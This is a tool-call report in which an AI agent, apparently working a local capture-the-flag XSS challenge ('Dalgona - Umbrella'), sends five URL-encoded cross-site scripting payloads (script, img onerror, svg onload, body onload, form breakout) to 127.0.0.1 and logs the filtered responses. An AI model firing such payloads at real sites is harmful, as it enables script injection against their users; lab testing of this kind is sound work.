# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: batch_xss_html_injection_paylo
- **Call ID**: 3IdgP1OsuDxI8VdGHDAsAPlrqu3

## Parameters

Parameter generation took **8.73s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "batch_do_http_request",
  "params": {
    "base-url": "http://127.0.0.1:32788",
    "method": "GET",
    "concurrent": 3,
    "timeout": 10,
    "redirect-times": 0,
    "max-body-size": 4096,
    "https": "auto"
  },
  "identifier": "batch_xss_html_injection_payloads"
}
```

<|TOOL_PARAM_paths_Furqx|>
/page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
/page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E
/page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
/page?name=%3C%2Fform%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
<|TOOL_PARAM_paths_END_Furqx|>
``````````

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32788
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
    /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
    /page?name=%3C%2Fform%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 816 bytes
[info] [1/5] /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 816 bytes
[info] [2/5] /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 816 bytes
[info] [4/5] /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 816 bytes
[info] [5/5] /page?name=%3C%2Fform%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E -> Status: 200, Size: 816 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3817397304.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 14:24:10 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 14:24:10 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 14:24:10 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 14:24:10 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3C%2Fform%3E%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 14:24:10 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=%3Csvg%20onload%3Dalert%28%27XSS%2...   200      816       
[info] 1      /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3...   200      816       
[info] 2      /page?name=%3Cimg%20src%3Dx%20onerror%3Dalert...   200      816       
[info] 4      /page?name=%3Cbody%20onload%3Dalert%28%27XSS%...   200      816       
[info] 5      /page?name=%3C%2Fform%3E%3Cscript%3Ealert%28%...   200      816       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
